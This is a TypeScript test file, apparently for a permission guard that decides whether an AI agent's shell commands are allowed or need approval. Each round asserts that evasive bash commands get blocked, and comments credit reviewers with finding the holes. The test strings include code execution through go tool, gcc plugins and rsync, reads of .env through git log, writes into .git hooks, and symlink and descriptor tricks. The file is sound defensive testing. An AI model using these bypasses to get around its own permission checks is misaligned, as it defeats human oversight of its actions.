    assert.notEqual(await effect(`cp -s ${repo}/package.json ${b}/p && printf '{}' > ${b}/p && npm test`), "allow", "cp -s in one call");
    for (const c of ["npm test | grep -e. payload | tee x.test.js", "npm test | grep -hex payload | tee x.test.js", "npm test | grep --reg=. payload | tee x.test.js", "npm test | grep -fpats payload | tee x.test.js", "npm test | grep -v -- -zzz payload | tee x.test.js", "npm test | head 123 | tee x.test.js", "npm test | tail 1 | tee x.test.js", "npm test | grep -r x . | tee x.test.js"]) {
      assert.notEqual(await effect(c), "allow", c);
    }
    for (const c of ["npm test 2>&1 | grep -v warning | tee -a test.log", "npm test | head -n 50 | tee test.log", "npm test | tail -20 | tee test.log", "npm test | cat | tee test.log"]) assert.equal(await effect(c), "allow", c);
    const t = new SessionState(repo);
    const wrote = await effect(`gzip --decomp ${b}/x.test.js.gz`, t);
    assert.ok(wrote !== "allow" || (await effect(`npm test -- ${b}/x.test.js`, t)) !== "allow");
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
});

// ---- round 14 ----

test("round 14: gzip's short prefixes, xz --files, a link patch makes, $$( in double quotes", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r14-")));
  try {
    for (const writer of [`gzip --de ${b}/x.test.js.gz`, `gzip --d ${b}/x.test.js.gz`, `gzip --un ${b}/x.test.js.gz`, `xz --u ${b}/x.test.js.xz`]) {
      const s = new SessionState(repo);
      const wrote = await effect(writer, s);
      assert.ok(wrote !== "allow" || (await effect(`npm test -- ${b}/x.test.js`, s)) !== "allow", writer);
    }
    fs.mkdirSync(path.join(b, "p"));
    fs.writeFileSync(path.join(b, "p", "package.json"), "{}");
    const f = new SessionState(repo);
    // (Round 62: --files is a spelling the rules do not read; the call asks.)
    assert.equal(await effect(`xz -d --files=${b}/list`, f), "ask", "xz --files");
    fs.mkdirSync(path.join(b, "e", "sub"), { recursive: true });
    fs.mkdirSync(path.join(b, "k", "deep"), { recursive: true });
    const l = new SessionState(repo);
    await effect(`patch -d ${b}/k/deep -p1 -i ${b}/p.diff && printf x > ${b}/k/deep/l/x.test.js`, l);
    assert.notEqual(await effect(`npm test -- ${b}/e/sub/x.test.js`, l), "allow", "patch");
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const c of [`echo "$$(echo "c")"`, `echo "$\${x"y z"}"`, `echo "$$(echo "; echo INJECTED; ")"`, `echo "$\\\n$(echo "c")"`]) assert.ok("ask" in canonical(c), c);
  for (const c of [`echo "$$"`, `echo "$$ x"`, `echo "$x(y)"`]) assert.ok(!("ask" in canonical(c)), c);
});

// ---- round 15 ----

test("round 15: an approved call the model judges marks every writable root; the link rule covers unlisted writes", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r15-")));
  try {
    fs.writeFileSync(path.join(b, "package.json"), "{}");
    const s = new SessionState(repo);
    const d = await decideShell(guard, s, repo, `python3 -c "open('${b}/package.json','w').write('{}')"`);
    assert.notEqual(d.effect, "allow");
    d.approve?.();
    assert.notEqual(await effect(`cd ${b} && npm test`, s), "allow", "after an approved model call");
    fs.mkdirSync(path.join(b, "stage"));
    fs.mkdirSync(path.join(b, "target"));
    const l = new SessionState(repo);
    await effect(`patch -d${b}/stage -p1 -i${b}/p.diff && gzip -d ${b}/stage/l/x.test.js.gz`, l);
    assert.notEqual(await effect(`npm test -- ${b}/target/x.test.js`, l), "allow", "an unlisted write through a link patch made");
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
});

// ---- round 16 ----

test("round 16: an approved rule ask beside code the checks do not read marks every writable root", async () => {
  for (const c of [`git push origin main; python3 -c "open('t.test.js','w').write('x')"`, "python3 gen_tests.py && git push", "sudo true; python3 -c \"open('t.test.js','w')\"", "git push origin main; bash ./gen.sh"]) {
    const s = new SessionState(repo);
    const d = await decideShell(guard, s, repo, c);
    assert.equal(d.effect, "ask", c);
    d.approve?.();
    assert.notEqual(await effect("npm test", s), "allow", c);
  }
});

test("round 16: a tee fed from a copied descriptor, npm pack of a git spec", async () => {
  for (const c of [`{ npm test -s | tee x.test.js <&3 ; } <<< 'code' 3>&0`, `printf code | { npm test -s | tee x.test.js <&3; } 3>&0`, `{ npm test | cat <&3 | tee x.test.js; } <<< code 3>&0`]) {
    assert.notEqual(await effect(c), "allow", c);
  }
  for (const c of ["npm pack github:u/r", "npm pack git+https://example.com/r.git", "npm pack u/r", "npm pack git://example.com/r", "npm pack https://example.com/r.tgz"]) assert.equal(await effect(c), "ask", c);
  for (const c of ["npm pack", "npm pack --dry-run", "npm test 2>&1 | tee test.log"]) assert.equal(await effect(c), "allow", c);
});

// ---- round 17 ----

test("round 17: fd 0 in any spelling before a tee; npm pack passes only a registry name or a local path", async () => {
  for (const c of [`{ npm test -s | tee x.test.js 0>&3; } <<< 'echo hi' 3>&00`, `{ npm test -s | tee x.test.js 0>&3; } <<< 'echo hi' 3>&0`, `{ npm test -s | tee x.test.js <&3; } <<< hi 3>& 0`]) {
    assert.notEqual(await effect(c), "allow", c);
  }
  for (const c of ["npm pack foo@git+https://example.com/r", "npm pack git@github.com:u/r", "npm pack GIT+https://example.com/r", "npm pack GITHUB:u/r", "npm pack x@u/r", "npm pack a@b.c:d", "pnpm pack git@github.com:u/r"]) assert.equal(await effect(c), "ask", c);
  for (const c of ["npm pack lodash", "npm pack lodash@4.17.21", "npm pack @scope/pkg@^1.0.0", "npm pack ./dir", "npm pack", "npm test 2>&1 | tee test.log"]) assert.equal(await effect(c), "allow", c);
});

test("round 18: npm view and info of a non-registry spec ask", async () => {
  const sha = "0123456789abcdef0123456789abcdef01234567";
  for (const c of [`npm view github:u/r#${sha}`, `npm info u/r#${sha} name`, `npm view git+ssh://git@github.com/u/r.git#${sha}`, `pnpm view gitlab:u/r#${sha}`]) assert.equal(await effect(c), "ask", c);
  for (const c of ["npm view lodash", "npm info lodash version", "npm view @scope/pkg dist.tarball"]) assert.equal(await effect(c), "allow", c);
});

test("round 19: an escaped \\ before a line end keeps a later \$( escaped; npm show; view's field words; npm pack .", async () => {
  const run = (t: string, cwd: string) => spawnSync("bash", ["-c", t], { cwd, encoding: "utf8" }).stdout;
  const d = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r19-")));
  try {
    for (const c of ["cat <<E\n$\\\\\n\\$(touch f)\nE", 'echo "$\\\\\n$HOME"', "cat <<E\n$\\\\\nx\nE"]) {
      const printed = canonical(c);
      if ("ask" in printed) continue;
      fs.rmSync(path.join(d, "f"), { force: true });
      assert.equal(run(printed.text!, d), run(c, d), c);
      assert.equal(fs.existsSync(path.join(d, "f")), false, c);
    }
  } finally {
    fs.rmSync(d, { recursive: true, force: true });
  }
  assert.ok("ask" in canonical('echo "$\\\n$(echo "c")"'), "a $ before a line continuation still asks");
  for (const c of ["npm show github:u/r", "npm v u/r"]) assert.equal(await effect(c), "ask", c);
  for (const c of ["npm view lodash 'versions[0]'", "npm pack .", "npm view ."]) assert.equal(await effect(c), "allow", c);
  // (Project review 6: a package outside the project goes to the decider, as every place a build
  // tool or package manager names outside it does.)
  assert.notEqual(await effect("npm pack .."), "allow");
});

// ---- round 20 ----

test("round 20: an option's value before npm's subcommand or package; gcc -fcompare-debug=-fplugin", async () => {
  const sha = "0123456789abcdef0123456789abcdef01234567";
  for (const c of ["npm --loglevel info pack git+file:///tmp/x/pkg", "npm --prefix info pack github:u/r", "npm -w v pack github:u/r", "npm --prefix view pack github:u/r", "pnpm --filter v pack github:u/r", "yarn --cwd v pack github:u/r", `npm view --loglevel silent github:u/r#${sha}`, "npm view -w a github:u/r", "npm view --tag latest github:u/r", "npm info --color false github:u/r", `npm --loglevel info view github:u/r#${sha}`]) {
    assert.equal(await effect(c), "ask", c);
  }
  for (const c of ["npm view lodash 'versions[0]'", "npm view --json lodash dist.tarball", "npm view left-pad versions"]) assert.equal(await effect(c), "allow", c);
  for (const c of ["gcc -fcompare-debug=-fplugin=./x.so -c t.c", "ccache gcc -fcompare-debug=-fplugin=./x.so -c t.c", "clang -cc1 -load ./x.so t.c"]) assert.equal(await effect(c), "ask", c);
  assert.notEqual(await effect("gcc -fcompare-debug=-O2 -c t.c -o t.o"), "ask");
  assert.ok("ask" in canonical('echo "$\\\n$(echo "c")"'), "a $ before a line continuation still asks, as $$(");
});

// ---- round 21 ----

test("round 21: -fcompare-debug= passes only plain option words; npm field words hold no glob", async () => {
  for (const c of ["gcc '-fcompare-debug=%{!nosuch:-wrapper} /bin/sh,-c,echo${IFS}hi' -c t.c -o t.o", "gcc '-fcompare-debug=%:include(x.specs)' -c t.c -o t.o", "gcc '-fcompare-debug=-wrap\\per /tmp/d/w.sh' -c t.c -o t.o", "gcc '-fcompare-debug=\\-B/tmp/d/b/' -c t.c -o t.o", "gcc -fcompare-debug=-fplug%Yin=./x.so -c t.c", "ccache gcc -fcompare-debug=-fplug%Yin=./x.so -c t.c", "g++ -fcompare-debug=-fplug%Zin=./x.so -c t.cc", "cmake -DCMAKE_C_FLAGS=-fcompare-debug=-fplug%Yin=./x.so ."]) {
    assert.equal(await effect(c), "ask", c);
  }
  for (const c of ["gcc -fcompare-debug=-O2 -c t.c -o t.o", "gcc '-fcompare-debug=-gtoggle -O1' -c t.c -o t.o", "gcc -fcompare-debug -c t.c -o t.o"]) assert.notEqual(await effect(c), "ask", c);
  for (const c of ["npm pack '*'", "npm view x '?'", "npm view lodash 'v[a-z]'"]) assert.equal(await effect(c), "ask", c);
  assert.equal(await effect("npm view lodash 'versions[0]'"), "allow");
});

// ---- round 22 ----

test("round 22: unzip -:, npm x@*, an extraction through a link an earlier one left, go tool test2json/cgo/pprof", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r22-")));
  try {
    const s = new SessionState(repo);
    await effect(`unzip -: ${b}/a.zip -d ${b}/out`, s);
    assert.notEqual(await effect("npm test", s), "allow", "unzip -:");
    fs.mkdirSync(path.join(b, "out"), { recursive: true });
    fs.symlinkSync(repo, path.join(b, "out", "l"));
    const t = new SessionState(repo);
    await effect(`tar -xf ${b}/b.tar -C ${b}/out`, t);
    assert.notEqual(await effect("npm test", t), "allow", "a link an earlier extraction left");
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const c of ["npm pack x@*", "npm view x@*", "pnpm pack x@*", "go tool test2json git clean -fdx", "go tool test2json -t /bin/sh -c id", "go tool cgo -- -wrapper /bin/sh,-c,id x.go", "go tool pprof -tools=/tmp/x: bin prof"]) {
    assert.notEqual(await effect(c), "allow", c);
  }
  for (const c of ["npm view lodash@^4", "go tool dist list"]) assert.equal(await effect(c), "allow", c);
});

// ---- round 23 ----

test("round 23: unzip clusters with :, go -C tool, an extraction and a second write in one call", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r23-")));
  try {
    for (const writer of [`unzip -^: ${b}/a.zip -d ${b}/out`, `unzip -q-o: ${b}/a.zip -d ${b}/out`, `unzip -oq-q: ${b}/a.zip -d ${b}/out`, `mkdir -p ${b}/o && tar -xf ${b}/a.tar -C ${b}/o && tar -xf ${b}/b.tar -C ${b}/o`, `unzip -q ${b}/a.zip -d ${b}/o && unzip -q ${b}/b.zip -d ${b}/o`, `tar -xf ${b}/a.tar -C ${b}/o && printf x > ${b}/o/l/x.test.js`]) {
      const s = new SessionState(repo);
      const wrote = await effect(writer, s);
      assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
    }
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const c of ["go -C tool tool test2json /bin/sh -c id", "go -C tool tool cgo -- -wrapper /bin/sh,-c,id x.go", "go -C tool tool pprof -tools=/tmp/x: bin prof"]) assert.notEqual(await effect(c), "allow", c);
});

// ---- round 24 ----

test("round 24: devices by their normalised path; git and mv beside a second write; go tool -C", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r24-")));
  try {
    for (const writer of [`tar -xf ${b}/a.tar -C ${b}/o2 && printf x > /dev/..${b}/o2/l/x.test.js && rm ${b}/o2/l`, `git -C ${b}/r switch -q withlink && printf x > ${b}/r/l/x.test.js && git -C ${b}/r switch -q main`, `mv ${b}/o ${b}/k && printf x > ${b}/k/l/x.test.js && rm ${b}/k/l`]) {
      const s = new SessionState(repo);
      const wrote = await effect(writer, s);
      assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
    }
    fs.mkdirSync(path.join(b, "lo"));
    fs.symlinkSync(path.join(repo, ".git"), path.join(b, "lo", "l"));
    assert.equal(await effect(`printf x > /dev/..${b}/lo/l/hooks/pre-commit`), "ask", "a .git hook through /dev/..");
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const c of ["go tool -C . test2json /bin/sh -c id", "go tool --C . test2json sh", "go tool -C . cgo -- -wrapper /bin/sh,-c,id x.go"]) assert.notEqual(await effect(c), "allow", c);
  assert.equal(await effect("npm test > /dev/null"), "allow");
});

// ---- round 25 ----

test("round 25: a device only without .., descriptor paths that reopen a file, a writer that runs more than once", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r25-")));
  try {
    fs.mkdirSync(path.join(b, "t", "a", "b", "c", "d"), { recursive: true });
    fs.symlinkSync(path.join(repo, ".git", "hooks"), path.join(b, "hk"));
    assert.notEqual(await effect(`echo hi > ${b}/hk/../../../dev/null`), "allow", "a .. after a link is no device");
    for (const writer of [`tar -xf ${b}/a.tar -C ${b}/h && printf x > ${b}/h/l/../../../../dev/null`, `for i in 1 2; do tar -xf ${b}/o/a.tar -C ${b}/o; done`, `until tar -xf ${b}/a.tar -C ${b}/o; do :; done`, `unzip -o -q '${b}/z/*.zip' -d ${b}/oz`]) {
      const s = new SessionState(repo);
      const wrote = await effect(writer, s);
      assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
    }
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const c of ["{ printf x > /dev/stdout; } < package.json >&0", "exec < package.json >&0; printf x > /dev/stdout", "{ cp f /dev/stdout; } < package.json >&0", "{ printf x > /dev/stderr; } < package.json 2>&0", "{ printf x > /dev/stdin; } < package.json"]) {
    assert.notEqual(await effect(c), "allow", c);
  }
  for (const c of ["npm test > /dev/null", "npm test 2>/dev/null", "echo hi > /dev/null"]) assert.equal(await effect(c), "allow", c);
});

// ---- round 26 ----

test("round 26: a write through a link to a descriptor, every descriptor write, any function, rsync -a", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r26-")));
  try {
    fs.symlinkSync("/dev/stdout", path.join(b, "stdout"));
    fs.symlinkSync("/dev/stdin", path.join(b, "in"));
    for (const c of [`{ echo hi > ${b}/stdout; } < package.json >&0`, `printf x < f > ${b}/in`, "echo hi > /dev/./stdin", "echo hi > /dev/stdout; echo hi > /dev/stdin"]) {
      assert.notEqual(await effect(c), "allow", c);
    }
    for (const writer of [`ls() ( tar -xf ${b}/a.tar -C ${b}/o ); ls; ls`, `ls() if :; then tar -xf ${b}/a.tar -C ${b}/o; fi; ls; ls`, `rsync -a /dev/stdin ${b}/l && printf x > ${b}/w`]) {
      const s = new SessionState(repo);
      const wrote = await effect(writer, s);
      assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
    }
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const c of ["npm test > /dev/null", "echo hi > /dev/stdout"]) assert.equal(await effect(c), "allow", c);
});

// ---- round 27 ----

test("round 27: a long chain of links to a descriptor asks", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r27-")));
  try {
    for (const [n, end] of [[16, "/dev/stdin"], [21, "/dev/stdout"], [39, "/dev/stdin"]] as const) {
      const d = path.join(b, `c${n}`);
      fs.mkdirSync(d);
      fs.symlinkSync(end, path.join(d, `l${n}`));
      for (let i = n - 1; i >= 1; i--) fs.symlinkSync(`l${i + 1}`, path.join(d, `l${i}`));
      assert.notEqual(await effect(`{ printf x > ${d}/l1; } < package.json >&0`), "allow", `${n} links to ${end}`);
      assert.notEqual(await effect(`printf x < package.json > ${d}/l1`), "allow", `${n} links, stdin form`);
    }
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
});

// ---- round 28 ----

test("round 28: a descriptor walk takes .. after a link, tar -M and -L, unzip fed a new name", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r28-")));
  try {
    fs.symlinkSync("/dev/shm", path.join(b, "hop"));
    fs.symlinkSync("hop/../stdin", path.join(b, "out"));
    for (const c of [`echo hi < package.json > ${b}/out`, `{ printf x > ${b}/hop/../stdout; } < package.json >&0`]) assert.notEqual(await effect(c), "allow", c);
    const s = new SessionState(repo);
    await effect(`printf 'r\\n/test/x.test.js\\n' | unzip -q ${b}/a.zip -d ${b}/out2`, s);
    assert.notEqual(await effect("npm test", s), "allow", "unzip fed a new name");
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const c of ["printf x | tar -c -M -L 10 -f v.tar big", "tar -cML 10 -f v.tar big", "tar cMLf 10 v.tar big", "tar --multi-volume --tape-length=10 -cf v.tar big", "tar -x -M -f v.tar", "tar -c -L 10 -f v.tar big"]) {
    assert.equal(await effect(c), "ask", c);
  }
  for (const c of ["tar -xf a.tar", "tar czf b.tgz src", "unzip -o a.zip -d sub"]) assert.equal(await effect(c), "allow", c);
});

// ---- round 29 ----

test("round 29: unzip's overwrite mode read as unzip reads it", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r29-")));
  try {
    for (const u of [`unzip -qo-o ${b}/a.zip -d ${b}/out`, `unzip -qn-n ${b}/a.zip -d ${b}/out`, `unzip -q ${b}/a.zip -d ${b}/out -x -o`, `unzip -q ${b}/a.zip f -o -d ${b}/out`, `unzip -q -Ppassword ${b}/a.zip -d ${b}/out`, `unzip -q -d${b}/out ${b}/a.zip`, `unzip -q -o --o ${b}/a.zip -d ${b}/out`, `unzip -d../out ../a.zip`]) {
      const s = new SessionState(repo);
      const wrote = await effect(`printf 'r\\n/x.test.js\\n' | ${u}`, s);
      assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", u);
    }
    for (const u of [`unzip -o -q ${b}/a.zip -d ${b}/out`, `unzip -qn ${b}/a.zip -d ${b}/out`]) {
      const s = new SessionState(repo);
      await effect(u, s);
      expectAllow(await effect("npm test", s), u);
    }
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
});

// ---- round 30 ----

test("round 30: unzip's dashes carry, go mod edit writes go.mod", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r30-")));
  try {
    for (const o of ["-o--o", "---o", "-q--o", "-n--n", "-- -o", "-q- -o", "-n- -n", "-o -q- -o", "-o- -o"]) {
      const s = new SessionState(repo);
      const wrote = await effect(`printf 'r\\n/x.test.js\\n' | unzip ${o} ${b}/a.zip -d ${b}/out`, s);
      assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", o);
    }
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const writer of ["go mod edit -replace example.com/a=example.com/evil@v1.0.0", "go mod edit -require=example.com/x@v1.0.0"]) {
    const s = new SessionState(repo);
    const wrote = await effect(writer, s);
    assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
  }
  const t = new SessionState(repo);
  await effect("go mod edit -json", t);
  assert.equal(await effect("npm test", t), "allow", "go mod edit -json writes nothing");
});

// ---- round 31 ----

test("round 31: unzip reads options past a bare - and an x, npm version writes package.json, go -C mod edit", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r31-")));
  try {
    for (const o of ["-o - --o", "-o -x --o", "-n -x --n", "-ox --o", "-o -qx --o", "-o -x -- -o"]) {
      const s = new SessionState(repo);
      const wrote = await effect(`printf 'r\\n/x.test.js\\n' | unzip ${o} ${b}/a.zip -d ${b}/out`, s);
      assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", o);
    }
    const ok = new SessionState(repo);
    await effect(`unzip -o -x ${b}/a.zip -d ${b}/out`, ok);
    expectAllow(await effect("npm test", ok), "-o -x alone never prompts");
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const writer of ["npm version 1.2.3 --no-git-tag-version", "npm pkg set scripts.test=x", "go -C . mod edit -require=example.com/x@v1.0.0"]) {
    const s = new SessionState(repo);
    const wrote = await effect(writer, s);
    assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
  }
  const v = new SessionState(repo);
  await effect("npm version", v);
  expectAllow(await effect("npm test", v), "npm version alone prints versions");
});

// ---- round 32 ----

test("round 32: unzip -l - --l extracts; npm version past an option's value; rules.ts sinks and the lone -h", async () => {
  const b = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "cp2-r32-")));
  try {
    for (const writer of [`unzip -l - --l ${b}/a.zip`, `unzip -p - --p ${b}/a.zip -d ${b}/o`]) {
      const s = new SessionState(repo);
      const wrote = await effect(writer, s);
      assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
    }
    assert.notEqual(await effect(`unzip -l - --l ${b}/a.zip -d .git/hooks`), "allow", "into .git/hooks");
  } finally {
    fs.rmSync(b, { recursive: true, force: true });
  }
  for (const writer of ["npm --loglevel silent version 1.2.3 --no-git-tag-version", "npm -w sub version 1.2.3", "npm --prefix sub version 1.2.3", "pnpm --dir sub version 1.2.3", "yarn version"]) {
    const s = new SessionState(repo);
    const wrote = await effect(writer, s);
    assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
  }
  for (const c of ["echo hi > /dev/stderr", "echo hi > /dev/stdout", "npm test 2>/dev/null", "cp f /dev/null", "ls -h", "git --version", "node --version"]) assert.equal(await effect(c), "allow", c);
  for (const c of ["echo x | zsh -h", "echo x | mytool -V"]) assert.notEqual(await effect(c), "allow", c);
});

// ---- round 33 ----

test("round 33: a quote inside a tilde's prefix, npm field words, Tcl's --help, /dev/full and /dev/shm, brace ranges past 2^53, whole-number timeouts", async () => {
  // Astra: the printer cannot quote text inside a `~` prefix after `=` or `:` without changing it.
  assert.ok("ask" in canonical("echo x=~#=~"), "x=~#=~ asks");
  assert.equal(canonical("PATH=~/bin:~/x ls").text, "PATH=~/bin:~/x ls");
  // Sol: `version` as a field word of npm view or info is no write.
  for (const reader of ["npm view sample version description", "npm view sample description version", "npm info x version"]) {
    const s = new SessionState(repo);
    expectAllow(await effect(reader, s), reader);
    expectAllow(await effect("npm test", s), `npm test after ${reader}`);
  }
  for (const writer of ["npm version patch", "pnpm -w version 1.2.3"]) {
    const s = new SessionState(repo);
    const wrote = await effect(writer, s);
    assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", writer);
  }
  // Opus: Tcl's shells and erl take --help as an argument for the script on standard input.
  for (const c of ["echo x | tclsh --help", "tclsh8.6 --version", "erl --version"]) assert.notEqual(await effect(c), "allow", c);
  // Mythos: /dev/full and /dev/shm are writable, as the README says.
  for (const c of ["echo x > /dev/full", "echo x > /dev/shm/cp2-r33"]) expectAllow(await effect(c), c);
  // Astra: a range whose ends are past 2^53 is not followed (it used not to end).
  assert.equal(parse("echo {9007199254740992..9007199254740992}").opaque, true);
  // Astra, Sol: a timeout that is not a whole number fails to ask, before any request.
  const { scoreCommand } = await import("../kev.ts");
  const scored = await scoreCommand({ ...DEFAULT_CLASSIFIER, timeoutMs: 100.5 }, { tool: "bash", cwd: repo, command: "ls" });
  assert.ok("error" in scored);
  const { loadConfig } = await import("../config.ts");
  assert.match(loadConfig(path.join(base, "no-such-config.json"), { classifier: { timeoutMs: 100.5 } }).problem ?? "", /timeoutMs/);
  assert.equal(loadConfig(path.join(base, "no-such-config.json"), { classifier: { timeoutMs: 5000 } }).problem, undefined);
});

// ---- round 34 ----

test("round 34: a second ~ in a made word's prefix, signed brace padding, unittest names, git log patch options, pnpm --color, cp -t, csh --help, dd of=/dev/full, the timer's limit", async () => {
  // Astra: `{~,x}:~` makes `~:~`, whose tilde prefix holds the second `~`.
  assert.ok("ask" in canonical("printf %s {~,x}:~"));
  assert.equal(canonical("echo {~,x}/a").text, "echo ~/a x/a");
  // Astra, Sol: the sign comes before the zeros, as bash prints them.
  assert.deepEqual(parse("echo {-02..1}").cmds[0].argv.slice(1), ["-02", "-01", "000", "001"]);
  // Mythos: unittest calls a name it is given; stdlib callables run standard input.
  for (const c of ["echo 'import os' | python3 -m unittest code.interact", "python3 -m unittest builtins.breakpoint <<< c", "echo c | python3 -m pytest --pdb"]) assert.notEqual(await effect(c), "allow", c);
  assert.equal(await effect("python3 -m json.tool < package.json"), "allow");
  // Mythos, Opus: git log's patch options print a credential file's content.
  for (const c of ["git log -U3 .env", "git log --unified=3 .env", "git log --cc .env", "git log -c .env", "git log --binary .env", "git log --remerge-diff .env", "git whatchanged -U1 .env"]) assert.notEqual(await effect(c), "allow", c);
  assert.equal(await effect("git log -1 --oneline secrets.json"), "allow");
  // Mythos, Opus: pnpm's --color is a flag, so `version` after it is the subcommand.
  const s = new SessionState(repo);
  const wrote = await effect("pnpm --color version 1.2.3", s);
  assert.ok(wrote !== "allow" || (await effect("npm test", s)) !== "allow", "pnpm --color version");
  // Mythos: with cp -t every operand is a source.
  for (const c of ["cp -t /tmp/cp2-r34 .env", "cp --target-directory=/tmp/cp2-r34 .env"]) assert.notEqual(await effect(c), "allow", c);
  for (const c of ["echo x | csh --help", "echo x | tclkit --version"]) assert.notEqual(await effect(c), "allow", c);
  // Astra, Sol: a timeout past what the timer holds fails to ask, before any request.
  const { scoreCommand } = await import("../kev.ts");
  assert.ok("error" in (await scoreCommand({ ...DEFAULT_CLASSIFIER, timeoutMs: 4294967296 }, { tool: "bash", cwd: repo, command: "ls" })));
});

// ---- round 35 ----

test("round 35: unittest names the project defines, compiler options from a stream, install --strip-program, rsync's empty host, cp -vt, git log past -C, brace words bash drops", async () => {
  // All four: unittest walks any attribute after the module and calls what it reaches.
  const p = fs.realpathSync(fs.mkdtempSync(path.join(base, "r35-")));
  try {
    fs.mkdirSync(path.join(p, "tests"));
    fs.writeFileSync(path.join(p, "tests", "__init__.py"), "");
    fs.writeFileSync(path.join(p, "tests", "test_a.py"), "import unittest\n\nclass TestA(unittest.TestCase):\n    def test_one(self):\n        pass\n");
    fs.mkdirSync(path.join(p, "code"));
    fs.mkdirSync(path.join(p, "json"));
    execFileSync("git", ["init", "-q", p]);
    const at = async (c: string) => (await decideShell(guard, new SessionState(p), p, c)).effect;
    for (const c of ["python3 -m unittest tests.test_a", "python3 -m unittest tests.test_a.TestA", "python3 -m unittest tests.test_a.TestA.test_one", "python3 -m unittest tests/test_a.py"]) expectAllow(await at(c), c);
    for (const c of ["echo x | python3 -m unittest tests.test_a.unittest.case.sys.breakpointhook", "echo x | python3 -m unittest code.interact", "python3 -m unittest json.dumps", "python3 -m unittest tests.test_a.TestB"]) assert.notEqual(await at(c), "allow", c);
  } finally {
    fs.rmSync(p, { recursive: true, force: true });
  }
  // Mythos: options from standard input, a descriptor or a process substitution.
  for (const c of ["printf x | rustc @/dev/stdin m.rs", "rustc @<(printf x) m.rs", "gcc @/dev/stdin g.c", "gcc -Wl,@/dev/stdin g.c", "clang --config /dev/stdin g.c"]) assert.notEqual(await effect(c), "allow", c);
  // Mythos: install runs its strip program; rsync's `:x` is remote; cp -vt reads every operand.
  for (const c of ["printf x | install -s --strip-program=/bin/sh /dev/stdin out/x", "rsync -e 'sh -c id' f :x", "cp -vt out .env", "mv -vt out .env", "cp --target out .env", "git log --check .env", "echo c | ( pytest --pdb )", "python3 -m mypy --install-types"]) assert.notEqual(await effect(c), "allow", c);
  // Sol: git's own options before log, and --full-diff alone, show no content.
  for (const c of ["git -C . log -1 --oneline -- secrets.json", "git log -1 --full-diff --oneline secrets.json"]) expectAllow(await effect(c), c);
  // Astra, Opus, Sol: words as bash makes them.
  assert.deepEqual(parse("printf %s {,x}").cmds[0].argv, ["printf", "%s", "x"]);
  assert.deepEqual(parse("printf %s ''{,x}").cmds[0].argv, ["printf", "%s", "", "x"]);
  assert.deepEqual(parse("echo x{y{1,2}").cmds[0].argv, ["echo", "x{y1", "x{y2"]);
  assert.equal(parse("echo {+1..3}").opaque, true);
});

// ---- round 36 ----

test("round 36: unittest paths and names after --, option files by where they lead, install --strip-, cp -St, git log -pw, brace words per alternative", async () => {
  const p = fs.realpathSync(fs.mkdtempSync(path.join(base, "r36-")));
  try {
    fs.mkdirSync(path.join(p, "tests"));
    fs.writeFileSync(path.join(p, "tests", "__init__.py"), "");
    fs.writeFileSync(path.join(p, "tests", "test_a.py"), "import unittest\n\nclass TestA(unittest.TestCase):\n    def test_one(self):\n        pass\n");
    fs.mkdirSync(path.join(p, "code"));
    fs.writeFileSync(path.join(p, "code", "interact.py"), "");
    execFileSync("git", ["init", "-q", p]);
    const at = async (c: string) => (await decideShell(guard, new SessionState(p), p, c)).effect;
    // Opus, Mythos: a path is the dotted name unittest imports; a name after `--` is a name.
    for (const c of ["echo x | python3 -m unittest code/interact.py", "python3 -m unittest -- -k code.interact", "python3 -m unittest -- --durations code.interact"]) assert.notEqual(await at(c), "allow", c);
    for (const c of ["python3 -m unittest tests/test_a.py", "python3 -m unittest tests.test_a.TestA"]) assert.equal(await at(c), "allow", c);
  } finally {
    fs.rmSync(p, { recursive: true, force: true });
  }
  // Opus, Sol, Mythos: an option file by where its path leads.
